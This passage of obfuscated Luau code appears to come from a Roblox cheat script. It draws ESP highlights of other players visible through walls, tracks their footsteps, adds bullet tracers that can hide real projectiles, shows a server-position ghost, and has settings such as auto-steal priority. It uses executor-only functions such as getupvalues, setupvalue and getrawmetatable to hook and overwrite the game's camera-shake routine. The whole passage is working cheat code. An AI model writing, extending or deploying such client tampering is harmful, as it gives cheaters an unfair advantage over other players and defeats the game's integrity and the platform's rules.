        local str_40 = "table"
        local v_978 = typeof(CarbonTheme) == str_40 and typeof(CarbonTheme.Accent2) == "Color3" and CarbonTheme.Accent2
          or v_977
        local v_979, v_980 = fn_279(tool2, v_976)
        local v_981, v_982 = fn_279(target16.Position, v_976)
        local beam2 = Instance.new("Beam")
        beam2.Attachment0 = v_980
        beam2.Attachment1 = v_982
        beam2.Color = ColorSequence.new(v_977, v_978)
        local num_80 = 0.16
        beam2.Width0 = 0.16
        beam2.Width1 = num_80
        beam2.FaceCamera = true
        beam2.Segments = 1
        beam2.LightEmission = 1
        beam2.Transparency = NumberSequence.new(0.5)
        beam2:SetAttribute("__AH", true)
        beam2.Parent = v_979
        local rec_55 = { pa = v_979, pb = v_981, startedAt = os.clock(), proj = target16 }
        tbl_121[#tbl_121 + 1] = rec_55
        task.defer(function()
          local flag_68 = false
          if target16.Parent then
            for _, el_145 in ipairs(target16:GetDescendants()) do
              if
                el_145:IsA("ProximityPrompt")
                or el_145:IsA("BillboardGui")
                or el_145:IsA("SurfaceGui")
                or el_145:IsA("Model")
                or el_145:IsA("Humanoid")
                or el_145:IsA("ClickDetector")
              then
                flag_68 = true
                break
              end
            end
          end
          if flag_68 then
            rec_55.startedAt = 0
            local function fn_282()
              v_979:Destroy()
            end
            fn_282()
            local function fn_283()
              v_981:Destroy()
            end
            fn_283()
          end
        end)
        task.spawn(function()
          for idx_50 = 1, 12 do
            if target16.Parent then
              local function fn_284()
                if target16.Transparency < 1 then
                  target16.Transparency = 1
                end
              end
              fn_284()
              for _, el_146 in ipairs(target16:GetDescendants()) do
                if
                  el_146:IsA("Beam")
                  or el_146:IsA("Trail")
                  or el_146:IsA("ParticleEmitter")
                  or el_146:IsA("Sparkles")
                then
                  local function fn_285()
                    el_146.Enabled = false
                  end
                  fn_285()
                elseif el_146:IsA("BasePart") then
                  local function fn_286()
                    el_146.Transparency = 1
                  end
                  fn_286()
                end
              end
              runService3.Heartbeat:Wait()
              continue
            end
            break
          end
        end)
        task.spawn(function()
          while true do
            if target16.Parent and settings.bulletTracers then
              if v_981.Parent then
                local function fn_287()
                  v_981.CFrame = CFrame.new(target16.Position)
                end
                fn_287()
                runService3.Heartbeat:Wait()
                continue
              end
            end
            break
          end
          rec_55.startedAt = os.clock()
        end)
      end))
    end
    do
      local tbl_122 = {}
      local v_983 = setmetatable({}, { __mode = "k" })
      local tbl_123 = {}
      local num_81 = 0
      local function fn_288()
        local camera11 = world2.CurrentCamera
        if not camera11 then
          return nil
        end
        local folder3 = camera11:FindFirstChild("AH_TRACERS_SAB")
        if not folder3 then
          folder3 = Instance.new("Folder")
          folder3.Name = "AH_TRACERS_SAB"
          folder3:SetAttribute("__AH", true)
          folder3.Parent = camera11
        end
        return folder3
      end
      local function fn_289(p_540, p_541)
        local part3 = Instance.new("Part")
        part3.Anchored = true
        part3.CanCollide = false
        part3.CanQuery = false
        part3.CanTouch = false
        part3.CastShadow = false
        part3.Transparency = 1
        part3.Size = Vector3.new(0.05, 0.05, 0.05)
        part3.CFrame = CFrame.new(p_540)
        part3:SetAttribute("__AH", true)
        part3.Parent = p_541
        local attachment2 = Instance.new("Attachment")
        attachment2.Parent = part3
        return part3, attachment2
      end
      local function fn_290()
        local str_41 = "table"
        local v_984 = typeof(CarbonTheme) == str_41 and typeof(CarbonTheme.Accent) == "Color3" and CarbonTheme.Accent
          or Color3.fromRGB(120, 200, 255)
        local v_985 = typeof(CarbonTheme) == "table" and typeof(CarbonTheme.Accent2) == "Color3" and CarbonTheme.Accent2
          or v_984
        return actions._cf195(v_984, state2.espFallback1),
          (actions._cf195(v_985, state2.espFallback2))
      end
      local function fn_291(target17)
        if target17:IsA("BasePart") then
          return target17.Position
        end
        local getGetPivot3 = function()
          return target17:GetPivot().Position
        end
        local v_986 = getGetPivot3()
        if v_986 then
          return v_986
        end
        return nil
      end
      local function fn_292(p_542, p_543)
        local attachment0 = p_542.Attachment0
        local attachment1 = p_542.Attachment1
        if not (attachment0 and attachment1) then
          return
        end
        local getWorldPosition = function()
          return attachment0.WorldPosition
        end
        local v_987 = getWorldPosition()
        local getWorldPosition2 = function()
          return attachment1.WorldPosition
        end
        local v_988 = getWorldPosition2()
        if not (v_987 and v_988) then
          return
        end
        local v_989, v_990 = fn_290()
        local v_991, v_992 = fn_289(v_987, p_543)
        local v_993, v_994 = fn_289(v_988, p_543)
        local beam3 = Instance.new("Beam")
        beam3.Attachment0 = v_992
        beam3.Attachment1 = v_994
        beam3.Color = ColorSequence.new(v_989, v_990)
        beam3.Width0 = 0.22
        beam3.Width1 = 0.12
        beam3.FaceCamera = true
        beam3.Segments = 1
        beam3.LightEmission = 1
        beam3.Transparency = NumberSequence.new(0.1)
        beam3:SetAttribute("__AH", true)
        beam3.Parent = v_991
        tbl_123[p_542] =
          { pa = v_991, pb = v_993, startedAt = os.clock(), src = p_542, beam = beam3 }
        num_81 += 1
        return true
      end
      local num_82 = 0
      trackConnection2(workspace.DescendantAdded:Connect(function(p_544)
        if not (settings.miscESP and settings.bulletTracers) then
          return
        end
        if p_544:IsA("Beam") and not p_544:GetAttribute("__AH") then
          if settings.hideRealProjectile then
            local function fn_293()
              p_544.Enabled = false
            end
            fn_293()
          end
          if num_81 < 20 then
            local startedAt23 = os.clock()
            if startedAt23 - num_82 < 0.12 then
              return
            end
            local v_995 = fn_288()
            if v_995 and fn_292(p_544, v_995) then
              num_82 = startedAt23
            end
          end
        end
      end))
      trackConnection2(runService3.Heartbeat:Connect(profiler:Wrap("Bullet tracers", function()
        local v_996 = settings.miscESP and settings.bulletTracers
        local startedAt24 = os.clock()
        for k_47, el_147 in pairs(tbl_123) do
          local v_997 = startedAt24 - el_147.startedAt
          if not v_996 or v_997 > 2.5 or not el_147.pa.Parent then
            local function fn_294()
              el_147.pa:Destroy()
            end
            fn_294()
            local function fn_295()
              el_147.pb:Destroy()
            end
            fn_295()
            tbl_123[k_47] = nil
            num_81 -= 1
          else
            if el_147.src.Parent then
              local attachment02 = el_147.src.Attachment0
              local attachment12 = el_147.src.Attachment1
              if attachment02 and attachment12 then
                local function fn_296()
                  el_147.pa.CFrame = CFrame.new(attachment02.WorldPosition)
                end
                fn_296()
                local function fn_297()
                  el_147.pb.CFrame = CFrame.new(attachment12.WorldPosition)
                end
                fn_297()
              end
            end
            if v_997 > 1.7 then
              local function fn_298()
                el_147.beam.Transparency = NumberSequence.new(0.1 + (v_997 - 1.7) * 1.28)
              end
              fn_298()
            end
          end
        end
        for idx_51 = #tbl_122, 1, -1 do
          local v_998 = tbl_122[idx_51]
          if not v_996 or startedAt24 - v_998.startedAt >= 4 or not v_998.pa.Parent then
            local function fn_299()
              v_998.pa:Destroy()
            end
            fn_299()
            local function fn_300()
              v_998.pb:Destroy()
            end
            fn_300()
            table.remove(tbl_122, idx_51)
          end
        end
        if not v_996 then
          local camera12 = world2.CurrentCamera
          local v_999 = camera12 and camera12:FindFirstChild("AH_TRACERS_SAB")
          if v_999 then
            local function fn_301()
              v_999:Destroy()
            end
            fn_301()
          end
          return
        end
        local v_1000 = world2:FindFirstChild("__PROJECTILES")
        if v_1000 then
          local v_1001 = fn_288()
          if v_1001 then
            for _, el_148 in ipairs(v_1000:GetChildren()) do
              if not (#tbl_122 >= 20) then
                if (el_148:IsA("Model") or el_148:IsA("BasePart")) and not v_983[el_148] then
                  v_983[el_148] = true
                  local v_1002 = fn_291(el_148)
                  local character41 = localPlayer2.Character
                  local v_1003 = character41 and character41:FindFirstChild("HumanoidRootPart")
                  character41 = character41 and character41:FindFirstChildOfClass("Tool")
                  character41 = character41 and character41:FindFirstChild("Handle")
                  character41 = character41 and character41.Position
                    or v_1003 and v_1003.Position
                  if v_1002 and character41 then
                    local v_1004, v_1005 = fn_290()
                    local v_1006, v_1007 = fn_289(character41, v_1001)
                    local v_1008, v_1009 = fn_289(v_1002, v_1001)
                    local beam4 = Instance.new("Beam")
                    beam4.Attachment0 = v_1007
                    beam4.Attachment1 = v_1009
                    beam4.Color = ColorSequence.new(v_1004, v_1005)
                    beam4.Width0 = 0.16
                    beam4.Width1 = 0.16
                    beam4.FaceCamera = true
                    beam4.Segments = 1
                    beam4.LightEmission = 1
                    beam4.Transparency = NumberSequence.new(0.5)
                    beam4:SetAttribute("__AH", true)
                    beam4.Parent = v_1006
                    tbl_122[#tbl_122 + 1] =
                      { pa = v_1006, pb = v_1008, startedAt = startedAt24 }
                    if settings.hideRealProjectile then
                      task.spawn(function()
                        for idx_52 = 1, 12 do
                          if el_148.Parent then
                            local function fn_302()
                              if el_148:IsA("BasePart") then
                                el_148.Transparency = 1
                              end
                              for _, el_149 in ipairs(el_148:GetDescendants()) do
                                if el_149:IsA("BasePart") then
                                  el_149.Transparency = 1
                                elseif
                                  el_149:IsA("Beam")
                                  or el_149:IsA("Trail")
                                  or el_149:IsA("ParticleEmitter")
                                  or el_149:IsA("Sparkles")
                                then
                                  el_149.Enabled = false
                                end
                              end
                            end
                            fn_302()
                            runService3.Heartbeat:Wait()
                            continue
                          end
                          break
                        end
                      end)
                    end
                    task.spawn(function()
                      while true do
                        if el_148.Parent and settings.bulletTracers and v_1008.Parent then
                          local v_1010 = fn_291(el_148)
                          if v_1010 then
                            v_1008.CFrame = CFrame.new(v_1010)
                            runService3.Heartbeat:Wait()
                            continue
                          end
                        end
                        break
                      end
                    end)
                  end
                end
                continue
              end
              break
            end
          end
        end
      end, "elapsed")))
    end
    local str_42 = "function"
    if typeof(getrendersteppedlist) == str_42 then
      local function fn_303()
        local tbl_124 = {}
        for _, el_150 in pairs(getrendersteppedlist()) do
          local str_43 = "table"
          local str_44 = type(el_150) == str_43
          if str_44 then
            str_44 = tostring(el_150.Name or "?")
          end
          str_44 = str_44 or "?"
          local v_1011 = type(el_150) == "table" and (el_150.Function or el_150["function"] or el_150)
            or el_150
          if type(v_1011) == "table" then
            local v_1012 = getrawmetatable(v_1011)
            if v_1012 then
              v_1012 = rawget(v_1012, "__call") or v_1012.__call
            end
            v_1011 = v_1012 or v_1011
          end
          if str_44 == "forge_updateCameraShake" and type(v_1011) == "function" then
            tbl_124[#tbl_124 + 1] = v_1011
          end
        end
        return tbl_124
      end
      local function fn_304()
        return setmetatable({}, { __newindex = function() end })
      end
      local function fn_305()
        local num_83 = 0
        for _, el_151 in ipairs(fn_303()) do
          local v_1013 = getupvalues(el_151)
          if v_1013 and type(v_1013[1]) == "table" then
            local v_1014 = getrawmetatable(v_1013[1])
            if not (v_1014 and rawget(v_1014, "__newindex")) then
              setupvalue(el_151, 1, fn_304())
              num_83 += 1
            end
          end
        end
        return num_83
      end
      fn_305()
      local num_84 = 0
      trackConnection2(runService3.Heartbeat:Connect(profiler:Wrap("Character chams", function()
        num_84 += 1
        if num_84 % 180 ~= 0 then
          return
        end
        fn_305()
      end, "elapsed")))
    end
    do
      local tbl_125 = {}
      local tbl_126 = {}
      local tbl_127 = {}
      local tbl_128 = {}
      local num_85 = 0
      local num_86 = 0
      local num_87 = 0
      local folder4 = nil
      local v_1015 = RaycastParams.new()
      v_1015.FilterType = Enum.RaycastFilterType.Exclude
      v_1015.RespectCanCollide = true
      local function fn_306(p_545)
        if settings.quickHide then
          return false
        end
        if p_545 == "Self" then
          return settings.miscESP
            and settings.selfChams
            and not actions.isCharacterHidden(localPlayer2.Character)
        end
        if p_545 == "Player" then
          return settings.eSPPlayer and settings.playerChams
        end
        if p_545 == "Brainrot" then
          return settings.eSPBrainrot and settings._6b49dc3fcb18
        end
        if p_545 == "Clone" then
          return settings.miscESP and settings.cloneESP
        end
        if p_545 == "Mine" then
          return settings.miscESP and settings.mineESP
        end
        if p_545 == "Server" then
          return settings.miscESP and settings.serverPosCham
        end
        if p_545 == "Delivery" then
          return settings.baseESP and settings.deliveryESP
        end
        if p_545 == "Priority" then
          return settings.autoStealPriority
        end
        if p_545 == "Target" then
          return true
        end
        return false
      end
      local function fn_307(p_546, p_547, p_548, p_549)
        v_1015.FilterDescendantsInstances = { p_546, folder4 }
        local v_1016 = world2:Raycast(p_547, Vector3.new(0, -p_548, 0), v_1015)
        if not v_1016 then
          return nil
        end
        local normal2 = v_1016.Normal
        p_549 = p_549 or Vector3.new(0, 0, -1)
        local v_1017 = p_549 - normal2 * p_549:Dot(normal2)
        if v_1017.Magnitude < 0.01 then
          v_1017 = normal2:Cross(Vector3.new(1, 0, 0))
        end
        if v_1017.Magnitude < 0.01 then
          return nil
        end
        local unit6 = v_1017.Unit:Cross(normal2).Unit
        return CFrame.fromMatrix(v_1016.Position + normal2 * 0.035, unit6, normal2, unit6:Cross(normal2))
      end
      local function fn_308(p_550, p_551, p_552)
        local v_1018 = p_550[p_551]
        if v_1018 then
          return v_1018
        end
        if not folder4 or not folder4.Parent then
          folder4 = Instance.new("Folder")
          folder4.Name = "AH_GroundEffects"
          folder4:SetAttribute("__AH", true)
          folder4.Parent = world2
        end
        local part4 = Instance.new("Part")
        local flag_69 = false
        part4.Anchored = true
        part4.CanCollide = flag_69
        part4.CanTouch = false
        part4.CanQuery = false
        part4.CastShadow = false
        part4.Transparency = 1
        part4.Size = Vector3.new(1, 0.02, 1)
        part4:SetAttribute("__AH", true)
        part4.Parent = folder4
        local surfaceGui = Instance.new("SurfaceGui")
        local top = Enum.NormalId.Top
        local point = Vector2.new(128, 128)
        surfaceGui.Face = top
        surfaceGui.CanvasSize = point
        surfaceGui.LightInfluence = 0
        surfaceGui.Enabled = false
        surfaceGui.AlwaysOnTop = true
        surfaceGui.Parent = part4
        local pnl_45 = Instance.new("Frame")
        pnl_45.BorderSizePixel = 0
        local point2 = Vector2.new(0.5, 0.5)
        local size11 = UDim2.fromScale(0.5, p_552 and 0.5 or 0.5)
        pnl_45.AnchorPoint = point2
        pnl_45.Position = size11
        pnl_45.Size = p_552 and UDim2.fromScale(0.87, 0.87) or UDim2.fromScale(0.55, 0.56)
        pnl_45.BackgroundTransparency = p_552 and 1 or 0
        pnl_45.Parent = surfaceGui
        local uICorner = Instance.new("UICorner")
        uICorner.CornerRadius = UDim.new(0.5, 0)
        uICorner.Parent = pnl_45
        local rec_56 = { part = part4, gui = surfaceGui, ink = pnl_45 }
        if p_552 then
          rec_56.stroke = Instance.new("UIStroke")
          rec_56.stroke.Thickness = 4
          rec_56.stroke.Parent = pnl_45
        else
          rec_56.toe = pnl_45:Clone()
          local toe2 = rec_56.toe
          local toe3 = rec_56.toe
          local size12 = UDim2.fromScale(0.62, 0.24)
          local size13 = UDim2.fromScale(0.5, 0.2)
          toe2.Size = size12
          toe3.Position = size13
          rec_56.toe.Parent = surfaceGui
        end
        p_550[p_551] = rec_56
        return rec_56
      end
      local function fn_309(p_553)
        for _, el_152 in ipairs(p_553) do
          el_152.part:Destroy()
        end
        table.clear(p_553)
        if #tbl_125 == 0 and #tbl_126 == 0 and folder4 then
          folder4:Destroy()
          folder4 = nil
        end
      end
      actions._cf311 = function()
        fn_309(tbl_125)
        table.clear(tbl_127)
        num_85 = 0
      end
      actions._cf312 = function()
        fn_309(tbl_126)
        table.clear(tbl_128)
        num_86 = 0
      end
      actions.markCategory = function(model, category, color)
        if not model or not model.Parent then
          return nil
        end
        state2.categoryMarks = state2.categoryMarks or setmetatable({}, { __mode = "k" })
        local categories = state2.categoryMarks[model]
        if not categories then
          categories = {}
          state2.categoryMarks[model] = categories
        end
        local highlight = categories[category]
        if not highlight or not highlight.Parent then
          highlight = Instance.new("Highlight")
          highlight.Adornee = model
          highlight:SetAttribute("__AH", true)
          highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
          highlight.Parent = actions.getHighlightFolder()
          categories[category] = highlight
        end
        highlight.OutlineColor = color or CarbonTheme.Accent2
        highlight.FillColor = highlight.OutlineColor
        highlight.FillTransparency = 1
        highlight.OutlineTransparency = 0.15
        return highlight
      end
      local function fn_310(p_554, p_555, p_556)
        for _, el_153 in ipairs(p_554) do
          if el_153.gui.Enabled then
            local v_1019 = p_556 and settings.waterSteps and fn_306(el_153.category)
              or not p_556
                and settings.footstepESP
                and settings.eSPPlayer
                and not settings.quickHide
            local v_1020 = p_555 - el_153.born
            if not v_1019 or not el_153.source.Parent or v_1020 >= el_153.life then
              el_153.gui.Enabled = false
            else
              local v_1021 = v_1020 / el_153.life
              if p_556 then
                local v_1022 = 0.35 + v_1021 * 2.3
                el_153.part.Size = Vector3.new(v_1022, 0.02, v_1022)
                el_153.stroke.Transparency = 0.1 + v_1021 * 0.9
              else
                local v_1023 = math.clamp((v_1021 - 0.5) * 2, 0, 1)
                local toe4 = el_153.toe
                el_153.ink.BackgroundTransparency = v_1023
                toe4.BackgroundTransparency = v_1023
              end
            end
          end
        end
      end
      trackConnection2(localPlayer2.CharacterAdded:Connect(function()
        actions._cf311()
        actions._cf312()
      end))
      trackConnection2(runService3.Heartbeat:Connect(function(p_557)
        if not running2 then
          return
        end
        num_87 += p_557
        if num_87 < 0.06 then
          return
        end
        num_87 = 0
        if settings.quickHide then
          if next(tbl_127) or #tbl_125 > 0 then
            actions._cf311()
          end
          if next(tbl_128) or #tbl_126 > 0 then
            actions._cf312()
          end
          return
        end
        local startedAt25 = os.clock()
        if not settings.waterSteps then
          if next(tbl_127) or #tbl_125 > 0 then
            actions._cf311()
          end
        else
          for k_48, el_154 in pairs(tbl_127) do
            if not k_48.Parent or startedAt25 - el_154.seen > 1.1 or not fn_306(el_154.category) then
              tbl_127[k_48] = nil
            else
              local v_1024 = k_48:GetPivot()
              local v_1025 = el_154.pos or v_1024.Position
              local v_1026 = v_1025 - el_154.lastPos
              local magnitude17 = Vector3.new(v_1026.X, 0, v_1026.Z).Magnitude
              local v_1027 = math.max(startedAt25 - el_154.lastAt, 0.001)
              el_154.lastPos = v_1025
              el_154.lastAt = startedAt25
              if
                not (not el_154.hum or el_154.hum.Health > 0 and el_154.hum.FloorMaterial ~= Enum.Material.Air)
                or magnitude17 > 12
                or magnitude17 / v_1027 < 1.5
              then
                el_154.distance = 0
              else
                el_154.distance = el_154.distance + magnitude17
                if el_154.distance >= 2 and startedAt25 >= el_154.nextAt then
                  local depth2 = el_154.depth
                  local lookVector3 = v_1024.LookVector
                  local v_1028 = fn_307(
                    k_48,
                    v_1025 + v_1024.RightVector * el_154.side * 0.45 + Vector3.new(0, 0.2, 0),
                    depth2,
                    lookVector3
                  )
                  el_154.distance = 0
                  el_154.nextAt = startedAt25 + 0.12
                  if v_1028 then
                    num_85 = num_85 % 48 + 1
                    local v_1029 = fn_308(tbl_125, num_85, true)
                    local category2 = el_154.category
                    v_1029.source = k_48
                    v_1029.category = category2
                    v_1029.born = startedAt25
                    v_1029.life = 0.65
                    local part5 = v_1029.part
                    local stroke2 = v_1029.stroke
                    local gui2 = v_1029.gui
                    local color6 = el_154.color
                    part5.CFrame = v_1028
                    stroke2.Color = color6
                    gui2.Enabled = true
                    el_154.side = -el_154.side
                  end
                end
              end
            end
          end
        end
        if not (settings.footstepESP and settings.eSPPlayer) then
          if next(tbl_128) or #tbl_126 > 0 then
            actions._cf312()
          end
        else
          for _, el_155 in ipairs(state2.cachedPlayers) do
            if el_155 ~= localPlayer2 then
              local character42 = el_155.Character
              local v_1030 = character42 and character42:FindFirstChild("HumanoidRootPart")
              local v_1031 = character42 and character42:FindFirstChildOfClass("Humanoid")
              local rec_57 = tbl_128[el_155]
              if not rec_57 or rec_57.char ~= character42 then
                if rec_57 then
                  for _, el_156 in ipairs(tbl_126) do
                    if el_156.source == rec_57.char then
                      el_156.gui.Enabled = false
                    end
                  end
                end
                rec_57 = { char = character42, nextAt = 0, side = 1 }
                tbl_128[el_155] = rec_57
              end
              if v_1030 and v_1031 and v_1031.Health > 0 and v_1031.FloorMaterial ~= Enum.Material.Air then
                local position27 = v_1030.Position
                local assemblyLinearVelocity6 = v_1030.AssemblyLinearVelocity
                if
                  Vector3.new(assemblyLinearVelocity6.X, 0, assemblyLinearVelocity6.Z).Magnitude
                    > 1.5
                  and startedAt25 >= rec_57.nextAt
                  and (not rec_57.pos or (position27 - rec_57.pos).Magnitude > 0.8)
                then
                  local v_1032 = fn_307(
                    character42,
                    position27 + v_1030.CFrame.RightVector * 0.45 * rec_57.side,
                    v_1031.HipHeight + v_1030.Size.Y * 0.5 + 1.5,
                    v_1030.CFrame.LookVector
                  )
                  if v_1032 then
                    num_86 = num_86 % 96 + 1
                    local v_1033 = fn_308(tbl_126, num_86, false)
                    local v_1034 = settings.footstepColor
                    local color7 = Color3.fromRGB(v_1034[1], v_1034[2], v_1034[3])
                    local v_1035 = math.clamp(tonumber(settings.footstepLifetime) or 4, 1, 8)
                    v_1033.source = character42
                    v_1033.born = startedAt25
                    v_1033.life = v_1035
                    local part6 = v_1033.part
                    local part7 = v_1033.part
                    local position28 = Vector3.new(0.65, 0.02, 1.1)
                    part6.CFrame = v_1032
                    part7.Size = position28
                    local ink2 = v_1033.ink
                    local toe5 = v_1033.toe
                    local gui3 = v_1033.gui
                    ink2.BackgroundColor3 = color7
                    toe5.BackgroundColor3 = color7
                    gui3.Enabled = true
                    local v_1036 = startedAt25 + 0.74
                    rec_57.side = -rec_57.side
                    rec_57.pos = position27
                    rec_57.nextAt = v_1036
                  end
                end
              else
                rec_57.pos = nil
              end
            end
          end
          for k_49, el_157 in pairs(tbl_128) do
            if not k_49.Parent then
              for _, el_158 in ipairs(tbl_126) do
                if el_158.source == el_157.char then
                  el_158.gui.Enabled = false
                end
              end
              tbl_128[k_49] = nil
            end
          end
        end
        fn_310(tbl_125, startedAt25, true)
        fn_310(tbl_126, startedAt25, false)
      end))
    end
    do
      local v_1037 = setmetatable({}, { __mode = "k" })
      local tbl_129 = {}
      local rec_58 = {
        Self = Color3.fromRGB(255, 65, 90),
        Player = Color3.fromRGB(255, 45, 45),
        Brainrot = Color3.fromRGB(255, 45, 45),
        Clone = Color3.fromRGB(95, 145, 255),
        Mine = Color3.fromRGB(190, 110, 255),
        Server = Color3.fromRGB(75, 220, 255),
        Delivery = Color3.fromRGB(80, 235, 190),
      }
      actions.getCategoryColor = function(category)
        if category == "Brainrot" or category == "Self" then
          return CarbonTheme.Accent
        end
        if category == "Player" then
          return state2.espRed or rec_58.Player
        end
        return rec_58[category] or CarbonTheme.Accent2
      end
      local function fn_311(model)
        local record = v_1037[model]
        if record then
          for part, transparency in pairs(record) do
            if part.Parent then
              part.LocalTransparencyModifier = transparency
            end
          end
          v_1037[model] = nil
        end
      end
      local function fn_312(model)
        if not model then
          return
        end
        local record = tbl_129[model]
        if record then
          if record.highlight then
            record.highlight:Destroy()
          end
          tbl_129[model] = nil
        end
        fn_311(model)
      end
      local function fn_313(model, _, category)
        if not model or not model.Parent then
          return nil
        end
        local record = tbl_129[model]
        if not record then
          local highlight = Instance.new("Highlight")
          highlight.Adornee = model
          highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
          highlight:SetAttribute("__AH", true)
          highlight.Parent = actions.getHighlightFolder()
          record = { highlight = highlight }
          tbl_129[model] = record
        end
        record.category = category or "Brainrot"
        local color = actions.getCategoryColor(record.category)
        record.highlight.FillColor = color
        record.highlight.OutlineColor = color
        record.highlight.FillTransparency = 0.65
        record.highlight.OutlineTransparency = 0.15
        record.highlight.Enabled = true
        return record.highlight
      end
      actions.applyChams = fn_313
      actions.removeChams = fn_312
      actions.clearChams = function()
        if state2.categoryMarks then
          for model, categories in pairs(state2.categoryMarks) do
            for _, highlight in pairs(categories) do
              highlight:Destroy()
            end
            state2.categoryMarks[model] = nil
          end
        end
        for k_50 in pairs(tbl_129) do
          fn_312(k_50)
        end
        for k_51 in pairs(v_1037) do
          fn_311(k_51)
        end
      end

      actions.clearModelChams = fn_312

      actions.clearObjectChams = fn_312
      actions._cf322 = function()
        for k_52, el_159 in pairs(tbl_129) do
          if el_159.category == "Delivery" then
            fn_312(k_52)
          end
        end
      end
      actions._cf323 = function(p_558)
        if not p_558 then
          fn_312(localPlayer2.Character)
        end
      end
      actions._cf324 = function(p_559)
        if not p_559 then
          for _, el_160 in ipairs(state2.cachedPlayers) do
            if el_160 ~= localPlayer2 then
              fn_312(el_160.Character)
            end
          end
        end
      end
      local flag_70 = false
      local flag_71 = false
      task.spawn(function()
        while running2 do
          task.wait(0.5)
          if running2 then
            local function fn_314()
              local v_1038 = actions.isCharacterHidden(localPlayer2.Character)
              if not settings.quickHide and settings.miscESP and settings.selfChams and not v_1038 then
                flag_70 = true
                fn_313(localPlayer2.Character, false, "Self")
              elseif flag_70 then
                flag_70 = false
                fn_312(localPlayer2.Character, v_1038)
              end
              if not settings.quickHide and settings.eSPPlayer and settings.playerChams then
                flag_71 = true
                for _, el_161 in ipairs(state2.cachedPlayers) do
                  if el_161 ~= localPlayer2 then
                    fn_313(el_161.Character, false, "Player")
                  end
                end
              elseif flag_71 then
                flag_71 = false
                for _, el_162 in ipairs(state2.cachedPlayers) do
                  if el_162 ~= localPlayer2 then
                    fn_312(el_162.Character)
                  end
                end
              end
              for k_53 in pairs(tbl_129) do
                if not k_53.Parent then
                  fn_312(k_53)
                end
              end
            end
            fn_314()
            continue
          end
          break
        end
      end)
    end
    do
      local tbl_130 = {}
      local v_1039 = nil
      local v_1040 = nil
      local num_88 = -1
      local flag_72 = false
      local flag_73 = true
      local function fn_315()
        local v_1041 = actions.getCategoryColor("Server")
        return v_1041, v_1041
      end
      local function fn_317()
        if v_1039 then
          local function fn_316()
            v_1039:Destroy()
          end
          fn_316()
        end
        v_1039 = nil
        v_1040 = nil
        num_88 = -1
      end
      actions._cf325 = fn_317
      local function fn_319(p_560)
        local huge15 = math.huge
        local v_1042 = -math.huge
        local tbl_131 = {}
        for _, el_163 in ipairs(p_560:GetDescendants()) do
          if el_163:IsA("BasePart") then
            tbl_131[#tbl_131 + 1] = el_163
            local y5 = el_163.Position.Y
            if y5 < huge15 then
              huge15 = y5
            end
            if v_1042 < y5 then
              v_1042 = y5
            end
          end
        end
        local v_1043, v_1044 = fn_315()
        local v_1045 = v_1042 - huge15
        for _, el_164 in ipairs(tbl_131) do
          local v_1046 = v_1045 > 0.01 and math.clamp((el_164.Position.Y - huge15) / v_1045, 0, 1)
            or 0
          local function fn_318()
            el_164:SetAttribute("__AH", true)
            el_164.Material = Enum.Material.ForceField
            el_164.Color = v_1043:Lerp(v_1044, v_1046)
            el_164.Transparency = 0
            el_164.Reflectance = 0
          end
          fn_318()
        end
      end
      local function fn_328()
        if v_1039 then
          local function fn_320()
            v_1039:Destroy()
          end
          fn_320()
          v_1039 = nil
        end
        v_1040 = nil
        local camera13 = world2.CurrentCamera
        local character43 = localPlayer2.Character
        if not (camera13 and character43 and character43:FindFirstChild("HumanoidRootPart")) then
          return
        end
        local archivable = character43.Archivable
        local function fn_321()
          character43.Archivable = true
        end
        fn_321()
        local getClone = function()
          return character43:Clone()
        end
        local v_1047 = getClone()
        local function fn_322()
          character43.Archivable = archivable
        end
        fn_322()
        if not (v_1047 and v_1047:IsA("Model")) then
          return
        end
        local function fn_323(parent5, p_561)
          local tbl_132 = {}
          while parent5 and parent5 ~= p_561 do
            table.insert(tbl_132, 1, parent5.Name)
            parent5 = parent5.Parent
          end
          return table.concat(tbl_132, "/")
        end
        local tbl_133 = {}
        for _, el_165 in ipairs(character43:GetDescendants()) do
          if el_165:IsA("BasePart") then
            tbl_133[fn_323(el_165, character43)] = el_165
          end
        end
        local tbl_134 = {}
        local tbl_135 = {}
        for _, el_166 in ipairs(v_1047:GetDescendants()) do
          if el_166:IsA("BasePart") then
            tbl_134[#tbl_134 + 1] = { p = el_166, path = fn_323(el_166, v_1047) }
          elseif
            el_166:IsA("Humanoid")
            or el_166:IsA("Script")
            or el_166:IsA("LocalScript")
            or el_166:IsA("ModuleScript")
            or el_166:IsA("Sound")
            or el_166:IsA("ParticleEmitter")
            or el_166:IsA("Decal")
            or el_166:IsA("Texture")
            or el_166:IsA("SurfaceAppearance")
            or el_166:IsA("Beam")
            or el_166:IsA("Trail")
            or el_166:IsA("Fire")
            or el_166:IsA("Smoke")
            or el_166:IsA("Sparkles")
            or el_166:IsA("Light")
            or el_166:IsA("BillboardGui")
            or el_166:IsA("SurfaceGui")
            or el_166:IsA("Constraint")
            or el_166:IsA("JointInstance")
            or el_166:IsA("Tool")
          then
            tbl_135[#tbl_135 + 1] = el_166
          end
        end
        for _, el_167 in ipairs(tbl_135) do
          local function fn_324()
            el_167:Destroy()
          end
          fn_324()
        end
        local tbl_136 = {}
        for _, el_168 in ipairs(tbl_134) do
          local p3 = el_168.p
          local v_1048 = tbl_133[el_168.path]
          if not v_1048 or p3.Transparency >= 0.95 then
            local function fn_325()
              p3:Destroy()
            end
            fn_325()
          else
            local function fn_326()
              p3.Anchored = true
              p3.CanCollide = false
              p3.CanQuery = false
              p3.CanTouch = false
              p3.Massless = true
              p3.CastShadow = false
            end
            fn_326()
            tbl_136[#tbl_136 + 1] = { g = p3, l = v_1048, startedAt = 0 }
          end
        end
        if #tbl_136 == 0 then
          local function fn_327()
            v_1047:Destroy()
          end
          fn_327()
          return
        end
        v_1047.Name = "AH_SRVPOS"
        v_1047:SetAttribute("__AH", true)
        v_1047.Parent = camera13
        fn_319(v_1047)
        task.delay(0.25, function()
          if v_1047.Parent then
            fn_319(v_1047)
          end
        end)
        v_1039 = v_1047
        v_1040 = tbl_136
        flag_73 = true
        num_88 = 0
        for _, el_169 in ipairs(character43:GetDescendants()) do
          if el_169:IsA("BasePart") then
            num_88 += 1
          end
        end
      end
      local heartbeat12 = runService3.Heartbeat
      local connect13 = heartbeat12.Connect
      local serverPosition = profiler:Wrap("Server position", function()
        local v_1049 = settings.quickHide
        if not v_1049 then
          v_1049 = not (settings.miscESP and settings.serverPosCham)
        end
        if v_1049 then
          if v_1039 then
            fn_317()
          end
          return
        end
        local v_1050 = actions.getCharacterRoot()
